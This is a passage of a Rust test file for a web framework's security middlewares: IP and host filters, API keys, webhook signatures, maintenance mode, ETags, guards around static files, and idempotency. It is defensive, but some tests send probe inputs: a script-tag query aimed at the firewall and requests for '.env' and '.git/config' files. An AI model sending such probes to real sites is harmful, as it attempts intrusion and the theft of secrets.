//! The guards of `mw` beside the shield (addresses, hosts, keys,
//! maintenance, signatures, `ETag`), and the middlewares written in Rythme
//! around what is not a route: static files, 404, 405.

mod support;

use support::{get, load_error, send, with_app, Answer};

use facile::runtime::Runtime;
use facile::testing::request;

// ----- addresses, keys, signatures ----------------------------------------------

const GUARDS: &str = r#"
fn ok(req) = "ok"

intranet = app("Intranet")
  |> on_get("/" ok)
  |> on_get("/notes" ok)
  |> middleware(mw.ip_filter({allow: [:private "203.0.113.0/24" "2001:db8::/32"] deny: ["203.0.113.66"]}))

partners = app("Partners")
  |> on_get("/" ok)
  |> middleware(mw.api_key(["cle-de-ada-0123456789" "cle-de-grace-0123456"] {query: "api_key"}))

app("Guards")
  |> on_get("/" ok)
  |> mount("/intranet" intranet)
  |> mount("/partners" partners)
  |> on_get("/custom" ok [mw.api_key("une-seule-cle-0123456789" {header: "x-partner-key"})])
  |> on_post("/hooks/github" ok [mw.signature("It's a Secret to Everybody" {provider: :github})])
  |> on_post("/hooks/own" ok [mw.signature("entre-nous" {header: "x-signature" prefix: "v1=" timestamp: "x-timestamp" tolerance: 60})])
  |> middleware(mw.ip_filter({deny: ["198.51.100.0/24"]}))
  |> settings({client_ip: :forwarded})
"#;

fn from(rt: &mut Runtime, ip: &str, method: &str, target: &str, headers: &[(&str, &str)], body: &str) -> Answer {
    let mut all = vec![("x-forwarded-for", ip)];
    all.extend_from_slice(headers);
    send(rt, method, target, &all, body)
}

#[test]
fn addresses_let_in_and_kept_out() {
    with_app("guards-ip", &[("app.ry", GUARDS)], |rt| {
        // The whole application: one network is kept out, the others get in.
        assert_eq!(from(rt, "192.0.2.1", "GET", "/", &[], "").body, "ok");
        let a = from(rt, "198.51.100.7", "GET", "/", &[], "");
        assert_eq!((a.status, a.body.as_str()), (403, "{\"error\":\"access denied\"}"));
        assert_eq!(from(rt, "198.51.101.7", "GET", "/", &[], "").status, 200);
        // A group for some addresses only, IPv4 and IPv6; `deny` wins over `allow`.
        for inside in ["203.0.113.7", "10.1.2.3", "192.168.1.20", "127.0.0.1", "2001:db8::7", "::ffff:203.0.113.7"] {
            assert_eq!(from(rt, inside, "GET", "/intranet", &[], "").status, 200, "{inside}");
            assert_eq!(from(rt, inside, "GET", "/intranet/notes", &[], "").status, 200, "{inside}");
        }
        for outside in ["192.0.2.1", "203.0.114.1", "203.0.113.66", "2001:db9::1", "198.51.100.7"] {
            assert_eq!(from(rt, outside, "GET", "/intranet", &[], "").status, 403, "{outside}");
            // What is below the group and is not a route is guarded too.
            assert_eq!(from(rt, outside, "GET", "/intranet/inconnu", &[], "").status, 403, "{outside}");
        }
        assert_eq!(from(rt, "203.0.113.7", "GET", "/intranet/inconnu", &[], "").status, 404);
        // A request without an address that can be read is no one's: not in an `allow` list.
        assert_eq!(send(rt, "GET", "/intranet", &[], "").status, 403);
        assert_eq!(send(rt, "GET", "/", &[], "").status, 200);
    });
}

#[test]
fn a_key_in_a_header_or_in_the_address() {
    with_app("guards-key", &[("app.ry", GUARDS)], |rt| {
        let ask = |rt: &mut Runtime, target: &str, headers: &[(&str, &str)]| from(rt, "192.0.2.1", "GET", target, headers, "");
        let a = ask(rt, "/partners", &[]);
        assert_eq!((a.status, a.body.as_str()), (401, "{\"error\":\"unauthorized\"}"));
        assert_eq!(a.header("www-authenticate"), Some("ApiKey header=\"x-api-key\""));
        // Each of the keys, in the header...
        assert_eq!(ask(rt, "/partners", &[("x-api-key", "cle-de-ada-0123456789")]).body, "ok");
        assert_eq!(ask(rt, "/partners", &[("X-Api-Key", "cle-de-grace-0123456")]).body, "ok");
        // ... or in the address, since the group says so.
        assert_eq!(ask(rt, "/partners?api_key=cle-de-ada-0123456789", &[]).body, "ok");
        assert_eq!(ask(rt, "/partners?page=2&api_key=cle-de-grace-0123456", &[]).body, "ok");
        for wrong in ["cle-de-ada-012345678", "cle-de-ada-01234567890", "", "CLE-DE-ADA-0123456789"] {
            assert_eq!(ask(rt, "/partners", &[("x-api-key", wrong)]).status, 401, "{wrong}");
            assert_eq!(ask(rt, &format!("/partners?api_key={wrong}"), &[]).status, 401, "{wrong}");
        }
        // The header, when there is one, is what counts.
        assert_eq!(ask(rt, "/partners?api_key=cle-de-ada-0123456789", &[("x-api-key", "fausse")]).status, 401);
        // Another header for one route, and no key in the address there.
        assert_eq!(ask(rt, "/custom", &[("x-partner-key", "une-seule-cle-0123456789")]).body, "ok");
        assert_eq!(ask(rt, "/custom", &[("x-api-key", "une-seule-cle-0123456789")]).status, 401);
        assert_eq!(ask(rt, "/custom?api_key=une-seule-cle-0123456789", &[]).status, 401);
        assert_eq!(ask(rt, "/", &[]).body, "ok");
    });
}

#[test]
fn the_body_of_a_webhook_is_signed() {
    with_app("guards-signature", &[("app.ry", GUARDS)], |rt| {
        let post =
            |rt: &mut Runtime, target: &str, headers: &[(&str, &str)], body: &str| from(rt, "192.0.2.1", "POST", target, headers, body);
        // GitHub's own example.
        let good = "sha256=757107ea0eb2509fc211221cce984b8a37570b6d7586c22c46f4379c8b043e17";
        assert_eq!(post(rt, "/hooks/github", &[("x-hub-signature-256", good)], "Hello, World!").body, "ok");
        let a = post(rt, "/hooks/github", &[("x-hub-signature-256", good)], "Hello, World?");
        assert_eq!((a.status, a.body.as_str()), (401, "{\"error\":\"invalid webhook signature\"}"));
        assert_eq!(post(rt, "/hooks/github", &[], "Hello, World!").status, 401);
        assert_eq!(post(rt, "/hooks/github", &[("x-hub-signature-256", "sha256=00")], "Hello, World!").status, 401);
        // One's own: a time in a header, signed with the body.
        let now = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_secs();
        let sign = |time: u64, body: &str| {
            let mac = facile::guards::hmac_sha256(b"entre-nous", &[time.to_string().as_bytes(), b".", body.as_bytes()]);
            format!("v1={}", facile::guards::hex(&mac))
        };
        let (time, signature) = (now.to_string(), sign(now, "{\"id\":1}"));
        assert_eq!(post(rt, "/hooks/own", &[("x-signature", &signature), ("x-timestamp", &time)], "{\"id\":1}").body, "ok");
        assert_eq!(post(rt, "/hooks/own", &[("x-signature", &signature), ("x-timestamp", &time)], "{\"id\":2}").status, 401);
        assert_eq!(post(rt, "/hooks/own", &[("x-signature", &signature)], "{\"id\":1}").status, 401);
        assert_eq!(post(rt, "/hooks/own", &[("x-signature", &signature[3..]), ("x-timestamp", &time)], "{\"id\":1}").status, 401);
        // Signed two minutes ago: a request sent again by someone who saw it go by.
        let (old, signature) = ((now - 120).to_string(), sign(now - 120, "{\"id\":1}"));
        assert_eq!(post(rt, "/hooks/own", &[("x-signature", &signature), ("x-timestamp", &old)], "{\"id\":1}").status, 401);
    });
}

#[test]
fn what_one_signs_is_what_the_check_computes() {
    const APP: &str = r#"
fn signe(req) = hmac_sha256("It's a Secret to Everybody" "Hello, World!")
app("Signe") |> on_get("/" signe)
"#;
    with_app("guards-hmac", &[("app.ry", APP)], |rt| {
        assert_eq!(get(rt, "/").body, "757107ea0eb2509fc211221cce984b8a37570b6d7586c22c46f4379c8b043e17");
    });
}

// ----- hosts -----------------------------------------------------------------------

#[test]
fn only_the_names_of_the_site() {
    const APP: &str = r#"
fn ok(req) = "ok"
app("Hosts") |> on_get("/" ok) |> middleware(mw.host_filter(["exemple.fr" "*.exemple.fr" :localhost]))
"#;
    with_app("guards-host", &[("app.ry", APP)], |rt| {
        for host in [
            "exemple.fr",
            "EXEMPLE.fr:443",
            "exemple.fr.",
            "api.exemple.fr",
            "a.b.exemple.fr:8080",
            "localhost",
            "localhost:3000",
            "127.0.0.1:3000",
            "[::1]:3000",
        ] {
            assert_eq!(send(rt, "GET", "/", &[("host", host)], "").status, 200, "{host}");
        }
        for host in ["pirate.exemple", "exemple.fr.pirate.exemple", "pirateexemple.fr", "203.0.113.7", "localhost.pirate.exemple"] {
            let a = send(rt, "GET", "/", &[("host", host)], "");
            assert_eq!((a.status, a.body.as_str()), (421, "{\"error\":\"unknown host\"}"), "{host}");
            // What is not a route is refused the same way.
            assert_eq!(send(rt, "GET", "/inconnu", &[("host", host)], "").status, 421, "{host}");
        }
        // A request with no `Host` at all (HTTP/1.0).
        let mut bare = request("GET", "/", &[], "");
        bare.headers.retain(|(name, _)| !bare.head[name.0 as usize..name.1 as usize].eq_ignore_ascii_case(b"host"));
        let (status, _, body) = facile::testing::parse_response(&rt.respond(&bare));
        assert_eq!((status, body.as_str()), (400, "{\"error\":\"missing Host header\"}"));
    });
}

// ----- maintenance -----------------------------------------------------------------

const MAINTENANCE: &str = r#"
fn ok(req) = "ok"
app("Travaux")
  |> on_get("/" ok)
  |> on_post("/ecrire" ok)
  |> on_get("/etat/detail" ok)
  |> health("/health")
  |> middleware(mw.maintenance({on: ON retry_after: 120 allow: ["203.0.113.7" "10.0.0.0/8"] exempt: ["/health" "/etat"] message: "De retour à 18 h."}))
  |> settings({client_ip: :forwarded})
"#;

#[test]
fn a_site_in_maintenance() {
    with_app("guards-maintenance", &[("app.ry", &MAINTENANCE.replace("ON", "true"))], |rt| {
        // Programs get JSON, with when to come back.
        let a = from(rt, "192.0.2.1", "GET", "/", &[], "");
        assert_eq!(
            (a.status, a.header("content-type"), a.body.as_str()),
            (503, Some("application/json"), "{\"error\":\"De retour à 18 h.\"}")
        );
        assert_eq!((a.header("retry-after"), a.header("cache-control")), (Some("120"), Some("no-store")));
        assert_eq!(from(rt, "192.0.2.1", "POST", "/ecrire", &[], "{}").status, 503);
        assert_eq!(from(rt, "192.0.2.1", "GET", "/inconnu", &[], "").status, 503);
        // Browsers get a page.
        let a = from(rt, "192.0.2.1", "GET", "/", &[("accept", "text/html,application/xhtml+xml")], "");
        assert_eq!((a.status, a.header("content-type"), a.header("retry-after")), (503, Some("text/html; charset=utf-8"), Some("120")));
        assert!(a.body.contains("<h1>") && a.body.contains("De retour à 18 h."), "{}", a.body);
        // The paths still served, with what is below them...
        assert_eq!(from(rt, "192.0.2.1", "GET", "/health", &[], "").status, 200);
        assert_eq!(from(rt, "192.0.2.1", "GET", "/etat/detail", &[], "").body, "ok");
        // ... and the addresses still let in.
        assert_eq!(from(rt, "203.0.113.7", "GET", "/", &[], "").body, "ok");
        assert_eq!(from(rt, "10.9.8.7", "POST", "/ecrire", &[], "{}").body, "ok");
        assert_eq!(from(rt, "203.0.113.8", "GET", "/", &[], "").status, 503);
    });
    // Off: decided when the application is loaded, nothing is looked at.
    with_app("guards-no-maintenance", &[("app.ry", &MAINTENANCE.replace("ON", "false"))], |rt| {
        assert_eq!(from(rt, "192.0.2.1", "GET", "/", &[], "").body, "ok");
    });
}

#[test]
fn the_environment_starts_the_maintenance() {
    const APP: &str = r#"
fn ok(req) = "ok"
app("Travaux") |> on_get("/" ok) |> middleware(mw.maintenance())
"#;
    // The only test of this program that reads the variable.
    for (value, status) in [("1", 503), ("true", 503), ("0", 200), ("false", 200), ("off", 200), ("", 200)] {
        std::env::set_var("MAINTENANCE", value);
        with_app("guards-maintenance-env", &[("app.ry", APP)], move |rt| {
            let a = get(rt, "/");
            assert_eq!(a.status, status, "MAINTENANCE={value}");
            if status == 503 {
                assert_eq!(
                    (a.header("retry-after"), a.body.as_str()),
                    (Some("300"), "{\"error\":\"the site is down for maintenance: try again later\"}")
                );
            }
        });
    }
    std::env::remove_var("MAINTENANCE");
    with_app("guards-maintenance-env", &[("app.ry", APP)], |rt| assert_eq!(get(rt, "/").status, 200));
}

// ----- ETag ------------------------------------------------------------------------

const ETAG: &str = r#"
fn accueil(req) = "bonjour"
fn echo(req) = unwrap_or(req.header("x-n") "rien")
fn propre(req) = "version 1" |> with_header("etag" "\"v1\"")
fn long(req) = repeat("abcdefghij" 300)
fn absent(req) = problem(404 "rien ici")
fn ecrit(req) = "bonjour"
app("Etag")
  |> on_get("/" accueil)
  |> on_get("/echo" echo)
  |> on_get("/propre" propre)
  |> on_get("/long" long)
  |> on_get("/absent" absent)
  |> on_post("/" ecrit)
  |> middleware(mw.etag())
  |> middleware(mw.compress())
"#;

#[test]
fn responses_named_by_their_content() {
    with_app("guards-etag", &[("app.ry", ETAG)], |rt| {
        // A response the cache keeps: named once, the same name each time.
        let first = get(rt, "/");
        let tag = first.header("etag").expect("an ETag").to_string();
        assert!(tag.starts_with("\"7-") && tag.ends_with('"') && tag.len() == 20, "{tag}");
        assert_eq!(get(rt, "/").header("etag"), Some(tag.as_str()));
        assert_eq!(first.headers.iter().filter(|(k, _)| k == "etag").count(), 1);
        // The browser has it: 304, without the body, with the name. On the first request too.
        for _ in 0..2 {
            let a = send(rt, "GET", "/", &[("if-none-match", &tag)], "");
            assert_eq!((a.status, a.body.as_str(), a.header("etag"), a.header("content-length")), (304, "", Some(tag.as_str()), None));
        }
        assert_eq!(send(rt, "GET", "/long", &[("if-none-match", "\"x\"")], "").status, 200);
        let long = get(rt, "/long").header("etag").unwrap().to_string();
        assert_eq!(send(rt, "GET", "/long", &[("if-none-match", &long)], "").status, 304);
        // Several names, a weak one, any: as browsers and proxies send them.
        for given in [format!("\"autre\", {tag}"), format!("W/{tag}"), "*".to_string()] {
            assert_eq!(send(rt, "GET", "/", &[("if-none-match", &given)], "").status, 304, "{given}");
        }
        assert_eq!(send(rt, "GET", "/", &[("if-none-match", "\"autre\"")], "").body, "bonjour");
        assert_eq!(send(rt, "HEAD", "/", &[("if-none-match", &tag)], "").status, 304);
        // A response computed at each request: its name follows its content.
        let one = send(rt, "GET", "/echo", &[("x-n", "un")], "");
        let two = send(rt, "GET", "/echo", &[("x-n", "deux")], "");
        let (tag_one, tag_two) = (one.header("etag").unwrap().to_string(), two.header("etag").unwrap().to_string());
        assert_ne!(tag_one, tag_two);
        assert_eq!(send(rt, "GET", "/echo", &[("x-n", "un"), ("if-none-match", &tag_one)], "").status, 304);
        let changed = send(rt, "GET", "/echo", &[("x-n", "deux"), ("if-none-match", &tag_one)], "");
        assert_eq!((changed.status, changed.body.as_str(), changed.header("etag")), (200, "deux", Some(tag_two.as_str())));
        // The same content has the same name, wherever it comes from.
        assert_eq!(send(rt, "GET", "/echo", &[("x-n", "bonjour")], "").header("etag"), Some(tag.as_str()));
        // A response that names itself keeps its name, written once.
        for _ in 0..2 {
            let a = get(rt, "/propre");
            assert_eq!(a.headers.iter().filter(|(k, _)| k == "etag").map(|(_, v)| v.as_str()).collect::<Vec<_>>(), ["\"v1\""]);
        }
        assert_eq!(send(rt, "GET", "/propre", &[("if-none-match", "\"v1\"")], "").status, 304);
        // Compressed or not, one name; a 304 has no body to compress.
        let a = send(rt, "GET", "/long", &[("accept-encoding", "gzip")], "");
        assert_eq!((a.header("content-encoding"), a.header("etag")), (Some("gzip"), Some(long.as_str())));
        // Only what is read, and found: no name for a POST, nor for an error.
        assert_eq!(send(rt, "POST", "/", &[("if-none-match", &tag)], "").header("etag"), None);
        assert_eq!(send(rt, "POST", "/", &[("if-none-match", &tag)], "").body, "bonjour");
        assert_eq!(get(rt, "/absent").header("etag"), None);
        assert_eq!(get(rt, "/nulle-part").header("etag"), None);
    });
}

// ----- middlewares written in Rythme, around everything -----------------------------

const GATE: &str = r#"
fn ok(req) = "ok"

## Lets in those who carry the pass; what it reads is in a header.
fn gate(req next) = if req.header("x-pass") == Some("yes") then next(req) else problem(401 "closed")

## Signs what went through it, whatever it is.
fn stamp(req next) = next(req) |> with_header("x-stamp" req.path)

fn members(req next) = if req.header("x-club") == Some("yes") then next(req) else problem(403 "members only")

club = app("Club")
  |> on_get("/" ok)
  |> assets("/files" "club")
  |> middleware(members)

app("Gate")
  |> on_get("/" ok)
  |> on_post("/write" ok)
  |> assets("/static" "public")
  |> mount("/club" club)
  |> middleware(stamp)
  |> middleware(gate)
"#;

fn gate_files() -> Vec<(&'static str, String)> {
    vec![
        ("app.ry", GATE.to_string()),
        ("public/a.txt", "bonjour\n".to_string()),
        ("public/long.txt", "abcdefghij".repeat(300)),
        ("public/.env", "SECRET=1\n".to_string()),
        ("public/.git/config", "[core]\n".to_string()),
        ("public/.well-known/security.txt", "Contact: mailto:a@exemple.fr\n".to_string()),
        ("public/page.html", "<p>ok</p><script>let a = 1</script>".to_string()),
        ("club/carte.txt", "membre\n".to_string()),
    ]
}

fn with_gate(name: &str, f: impl FnOnce(&mut Runtime) + Send + 'static) {
    let files = gate_files();
    let files: Vec<(&str, &str)> = files.iter().map(|(k, v)| (*k, v.as_str())).collect();
    with_app(name, &files, f);
}

const PASS: (&str, &str) = ("x-pass", "yes");

#[test]
fn the_middlewares_of_the_application_guard_its_static_files() {
    with_gate("guards-gate-files", |rt| {
        // Without the pass: the file is not given, and the refusal went through the middleware before.
        let a = get(rt, "/static/a.txt");
        assert_eq!((a.status, a.body.as_str(), a.header("x-stamp")), (401, "{\"error\":\"closed\"}", Some("/static/a.txt")));
        assert_eq!(a.header("etag"), None);
        // With it: the file as it is, with what the middlewares added.
        let a = send(rt, "GET", "/static/a.txt", &[PASS], "");
        assert_eq!((a.status, a.body.as_str(), a.header("x-stamp")), (200, "bonjour\n", Some("/static/a.txt")));
        assert_eq!((a.header("content-type"), a.header("cache-control")), (Some("text/plain; charset=utf-8"), Some("no-cache")));
        let etag = a.header("etag").expect("its ETag").to_string();
        assert_eq!(a.header("file"), None);
        // The browser has it already: 304, through the middlewares too.
        let a = send(rt, "GET", "/static/a.txt", &[PASS, ("if-none-match", &etag)], "");
        assert_eq!(
            (a.status, a.body.as_str(), a.header("x-stamp"), a.header("etag")),
            (304, "", Some("/static/a.txt"), Some(etag.as_str()))
        );
        assert_eq!(send(rt, "GET", "/static/a.txt", &[("if-none-match", &etag)], "").status, 401);
        // `HEAD`, and a large file compressed for who accepts it.
        let a = send(rt, "HEAD", "/static/a.txt", &[PASS], "");
        assert_eq!((a.status, a.body.as_str(), a.header("content-length")), (200, "", Some("8")));
        let a = send(rt, "GET", "/static/long.txt", &[PASS, ("accept-encoding", "gzip")], "");
        assert_eq!((a.status, a.header("content-encoding"), a.header("x-stamp")), (200, Some("gzip"), Some("/static/long.txt")));
        assert_eq!(send(rt, "GET", "/static/long.txt", &[PASS], "").body, "abcdefghij".repeat(300));
        // Hidden files stay hidden, whoever asks.
        for path in ["/static/.env", "/static/.git/config"] {
            assert_eq!(get(rt, path).status, 401, "{path}");
            assert_eq!(send(rt, "GET", path, &[PASS], "").status, 404, "{path}");
        }
        assert_eq!(send(rt, "GET", "/static/.well-known/security.txt", &[PASS], "").body, "Contact: mailto:a@exemple.fr\n");
        // Facile's own files are everyone's.
        assert_eq!(get(rt, "/_facile/facile.css").status, 200);
        assert_eq!(get(rt, "/_facile/facile.css").header("x-stamp"), None);
    });
}

#[test]
fn they_see_the_paths_without_a_route_too() {
    with_gate("guards-gate-404", |rt| {
        // 404: refused without the pass, the usual answer with it, signed by the middleware.
        assert_eq!(get(rt, "/nulle-part").status, 401);
        let a = send(rt, "GET", "/nulle-part", &[PASS], "");
        assert_eq!((a.status, a.body.as_str(), a.header("x-stamp")), (404, "{\"error\":\"not found\"}", Some("/nulle-part")));
        let a = send(rt, "GET", "/nulle-part", &[PASS, ("accept", "text/html")], "");
        assert_eq!((a.status, a.header("content-type"), a.header("x-stamp")), (404, Some("text/html; charset=utf-8"), Some("/nulle-part")));
        assert!(a.body.contains("404"), "{}", a.body);
        // 405 and the answer to `OPTIONS`, with their `Allow`.
        assert_eq!(send(rt, "DELETE", "/write", &[], "").status, 401);
        let a = send(rt, "DELETE", "/write", &[PASS], "");
        assert_eq!((a.status, a.header("allow"), a.header("x-stamp")), (405, Some("POST"), Some("/write")));
        assert_eq!(send(rt, "OPTIONS", "/write", &[], "").status, 401);
        let a = send(rt, "OPTIONS", "/write", &[PASS], "");
        assert_eq!((a.status, a.header("allow"), a.header("x-stamp"), a.body.as_str()), (204, Some("POST"), Some("/write"), ""));
        // The routes, as before.
        assert_eq!(get(rt, "/").status, 401);
        let a = send(rt, "GET", "/", &[PASS], "");
        assert_eq!((a.body.as_str(), a.header("x-stamp")), ("ok", Some("/")));
    });
}

#[test]
fn the_middlewares_of_a_group_guard_what_is_below_its_prefix() {
    with_gate("guards-gate-group", |rt| {
        const CLUB: (&str, &str) = ("x-club", "yes");
        // The files of the group: the application's middlewares first, then the group's.
        assert_eq!(get(rt, "/club/files/carte.txt").status, 401);
        let a = send(rt, "GET", "/club/files/carte.txt", &[PASS], "");
        assert_eq!((a.status, a.body.as_str(), a.header("x-stamp")), (403, "{\"error\":\"members only\"}", Some("/club/files/carte.txt")));
        let a = send(rt, "GET", "/club/files/carte.txt", &[PASS, CLUB], "");
        assert_eq!((a.status, a.body.as_str()), (200, "membre\n"));
        // What is below the prefix and is nothing: the group answers first.
        assert_eq!(send(rt, "GET", "/club/inconnu", &[PASS], "").status, 403);
        assert_eq!(send(rt, "GET", "/club/inconnu", &[PASS, CLUB], "").status, 404);
        assert_eq!(send(rt, "POST", "/club", &[PASS], "").status, 403);
        assert_eq!(send(rt, "POST", "/club", &[PASS, CLUB], "").status, 405);
        // Beside the prefix, the group has no say.
        assert_eq!(send(rt, "GET", "/clubhouse", &[PASS], "").status, 404);
        assert_eq!(send(rt, "GET", "/static/a.txt", &[PASS], "").status, 200);
        assert_eq!(send(rt, "GET", "/club", &[PASS, CLUB], "").body, "ok");
    });
}

#[test]
fn a_middleware_may_answer_in_place_of_a_file_or_change_what_goes_with_it() {
    const APP: &str = r#"
fn swap(req next) = if req.path == "/static/a.txt" then "autre chose" else next(req)
fn seen(req next)
  res = next(req)
  with_header(res "x-seen" "{res.status} {len(res.body)}")
end
fn broken(req next) = if req.path == "/static/casse.txt" then next(req).nothing else next(req)
app("Replace") |> assets("/static" "public") |> middleware(seen) |> middleware(swap) |> middleware(broken)
"#;
    let image: Vec<u8> = b"\x89PNG\r\n\x1a\n\xff\xfe\x00octets".to_vec();
    let dir_image = image.clone();
    // Bytes that are not text: written by hand in the folder of the test.
    let files = [("app.ry", APP), ("public/a.txt", "bonjour\n"), ("public/b.txt", "au revoir\n"), ("public/casse.txt", "x")];
    let dir = std::env::temp_dir().join(format!("facile-test-guards-replace-{}", std::process::id()));
    with_app("guards-replace", &files, move |rt| {
        std::fs::write(dir.join("public/image.png"), &dir_image).unwrap();
        // Another answer in place of the file.
        let a = get(rt, "/static/a.txt");
        assert_eq!((a.status, a.body.as_str(), a.header("etag"), a.header("x-seen")), (200, "autre chose", None, Some("200 11")));
        // The file, whose content the middleware does not hold: its status and its headers.
        let a = get(rt, "/static/b.txt");
        assert_eq!((a.status, a.body.as_str(), a.header("x-seen")), (200, "au revoir\n", Some("200 0")));
        assert!(a.header("etag").is_some());
        // Bytes go through untouched.
        let raw = rt.respond(&request("GET", "/static/image.png", &[], ""));
        assert!(raw.ends_with(&image), "{raw:?}");
        assert!(String::from_utf8_lossy(&raw).contains("content-type: image/png"));
        // A middleware that fails: the error of the application, not the file.
        assert_eq!(get(rt, "/static/casse.txt").status, 500);
        assert_eq!(get(rt, "/static/b.txt").status, 200);
    });
}

#[test]
fn a_file_sent_by_a_handler_goes_through_middlewares_untouched() {
    const APP: &str = r#"
fn tag(req next) = next(req) |> with_header("x-tag" "1")
fn pass(req next) = next(req)
fn image(req) = send_file("image.png")
app("Octets") |> on_get("/direct" image) |> on_get("/tagged" image [tag]) |> on_get("/passed" image [pass tag pass])
"#;
    let image: Vec<u8> = b"\x89PNG\r\n\x1a\n\xff\xfe\x00octets".to_vec();
    let dir = std::env::temp_dir().join(format!("facile-test-guards-bytes-{}", std::process::id()));
    with_app("guards-bytes", &[("app.ry", APP)], move |rt| {
        std::fs::write(dir.join("image.png"), &image).unwrap();
        for path in ["/direct", "/tagged", "/passed"] {
            let raw = rt.respond(&request("GET", path, &[], ""));
            assert!(raw.ends_with(&image), "{path}: {raw:?}");
            assert_eq!(String::from_utf8_lossy(&raw).contains("x-tag: 1"), path != "/direct", "{path}");
        }
    });
}

// ----- the function told of refusals -------------------------------------------------

#[test]
fn a_function_that_fails_changes_nothing_to_the_refusal() {
    const APP: &str = r#"
fn ok(req) = "ok"
fn dit(req) = unwrap_or(kv.get("dit") "rien")
fn note(event)
  kv.set("dit" "{event.guard} {event.enforced} {event.request_id}")
  event.nothing
end
app("Raconte")
  |> on_get("/" ok)
  |> on_get("/dit" dit)
  |> middleware(mw.shield({on_event: note without: [:request_id :rate_limit]}))
"#;
    with_app("guards-events", &[("app.ry", APP)], |rt| {
        assert_eq!(get(rt, "/dit").body, "rien");
        // The function stops on an error after it wrote: the refusal is what it would have been.
        let a = get(rt, "/?q=%3Cscript%3E");
        assert_eq!((a.status, a.body.as_str()), (403, "{\"error\":\"request refused by the firewall\"}"));
        // Without request ids, there is none to tell.
        assert_eq!(get(rt, "/dit").body, ":waf true None");
        assert_eq!(get(rt, "/").body, "ok");
    });
}

// ----- mw.idempotency({store: :kv}) on the databases servers share ------------------

/// Loads `tests/apps/idempotency/partage.ry` on a database, as one server of several would.
fn a_server(url: &str, f: impl FnOnce(&mut Runtime) + Send + 'static) {
    let entry = support::apps().join("idempotency/partage.ry");
    let url = url.to_string();
    support::on_worker(move || {
        let mut rt = Runtime::load(&entry, false).expect("the application loads");
        rt.settings.database = Some(url);
        rt.start(true).expect("it starts");
        f(&mut rt);
    });
}

#[test]
fn the_answers_are_in_the_database_the_servers_share() {
    let dir = std::env::temp_dir().join(format!("facile-test-guards-idempotency-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    let mut bases = vec![("sqlite".to_string(), format!("sqlite://{}", dir.join("base.db").display()))];
    for (name, variable) in [("postgres", "FACILE_TEST_POSTGRES"), ("mysql", "FACILE_TEST_MYSQL"), ("redis", "FACILE_TEST_REDIS")] {
        if let Some(url) = std::env::var(variable).ok().filter(|u| !u.is_empty()) {
            bases.push((name.to_string(), url));
        }
    }
    // A key no earlier run of the tests used.
    let now = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_nanos();
    for (name, url) in bases {
        let key = format!("partage-{name}-{now}");
        let headers = move |key: &str| {
            vec![("idempotency-key".to_string(), key.to_string()), ("content-type".to_string(), "application/json".to_string())]
        };
        let (tx, rx) = std::sync::mpsc::channel::<String>();
        let (k, h, n) = (key.clone(), headers, name.clone());
        a_server(&url, move |rt| {
            let hs = h(&k);
            let hs: Vec<(&str, &str)> = hs.iter().map(|(a, b)| (a.as_str(), b.as_str())).collect();
            let first = send(rt, "POST", "/payer", &hs, "{}");
            assert_eq!((first.status, first.header("idempotent-replayed")), (201, None), "{n}: {}", first.body);
            tx.send(first.body).unwrap();
        });
        let first = rx.recv().unwrap();
        // Another server: nothing of the first one's memory, the same database.
        facile::idempotency::forget();
        let (k, n) = (key.clone(), name.clone());
        a_server(&url, move |rt| {
            let hs = headers(&k);
            let hs: Vec<(&str, &str)> = hs.iter().map(|(a, b)| (a.as_str(), b.as_str())).collect();
            let again = send(rt, "POST", "/payer", &hs, "{}");
            assert_eq!(
                (again.status, again.body.as_str(), again.header("idempotent-replayed")),
                (201, first.as_str(), Some("true")),
                "{n}"
            );
            assert_eq!(again.header("x-caisse"), Some("1"), "{n}");
            // The same key for another request, there too.
            assert_eq!(send(rt, "POST", "/payer", &hs, "{\"autre\": 1}").status, 422, "{n}");
            // An image comes back byte for byte from the store.
            let image = std::fs::read(support::apps().join("idempotency/octets.bin")).unwrap();
            let image_key = format!("{k}-image");
            let ask = |rt: &mut Runtime| rt.respond(&request("POST", "/image", &[("idempotency-key", &image_key)], ""));
            assert!(ask(rt).ends_with(&image), "{n}");
            facile::idempotency::forget();
            let again = ask(rt);
            assert!(again.ends_with(&image) && String::from_utf8_lossy(&again).contains("idempotent-replayed: true"), "{n}");
        });
    }
    let _ = std::fs::remove_dir_all(&dir);
}

// ----- the cache of pure responses -------------------------------------------------

#[test]
fn a_kept_response_still_goes_through_the_guards() {
    const APP: &str = r#"
fn ok(req) = "ok"
fn gate(req next) = if req.header("x-pass") == Some("yes") then next(req) else problem(401 "closed")
fn piece(req) = send_file(req.params.nom {root: "pieces"})
app("Kept")
  |> on_get("/" ok)
  |> on_get("/gated" ok [gate])
  |> on_get("/pieces/:nom" piece)
  |> middleware(mw.api_key("une-seule-cle-0123456789"))
  |> middleware(mw.ip_filter({deny: ["198.51.100.0/24"]}))
  |> settings({client_ip: :forwarded})
"#;
    with_app("guards-kept", &[("app.ry", APP), ("pieces/a.txt", "un\n")], |rt| {
        const KEY: (&str, &str) = ("x-api-key", "une-seule-cle-0123456789");
        // `ok` reads nothing: its response is kept. The guards run before the cache, at each request.
        for _ in 0..3 {
            assert_eq!(from(rt, "192.0.2.1", "GET", "/", &[KEY], "").body, "ok");
            assert_eq!(from(rt, "192.0.2.1", "GET", "/", &[], "").status, 401);
            assert_eq!(from(rt, "198.51.100.9", "GET", "/", &[KEY], "").status, 403);
        }
        // A middleware that reads a header makes its route computed each time.
        for _ in 0..3 {
            assert_eq!(from(rt, "192.0.2.1", "GET", "/gated", &[KEY, ("x-pass", "yes")], "").body, "ok");
            assert_eq!(from(rt, "192.0.2.1", "GET", "/gated", &[KEY], "").status, 401);
        }
        // A file read at each request: what changes on the disk is what is sent.
        assert_eq!(from(rt, "192.0.2.1", "GET", "/pieces/a.txt", &[KEY], "").body, "un\n");
        let dir = std::env::temp_dir().join(format!("facile-test-guards-kept-{}", std::process::id()));
        std::fs::write(dir.join("pieces/a.txt"), "deux\n").unwrap();
        assert_eq!(from(rt, "192.0.2.1", "GET", "/pieces/a.txt", &[KEY], "").body, "deux\n");
    });
}

// ----- what is refused when the application is loaded ------------------------------

#[test]
fn options_that_are_wrong_say_what_to_write() {
    let app = |middleware: &str| format!("fn ok(req) = \"ok\"\napp(\"Faux\") |> on_get(\"/\" ok) |> middleware({middleware})\n");
    for (middleware, said) in [
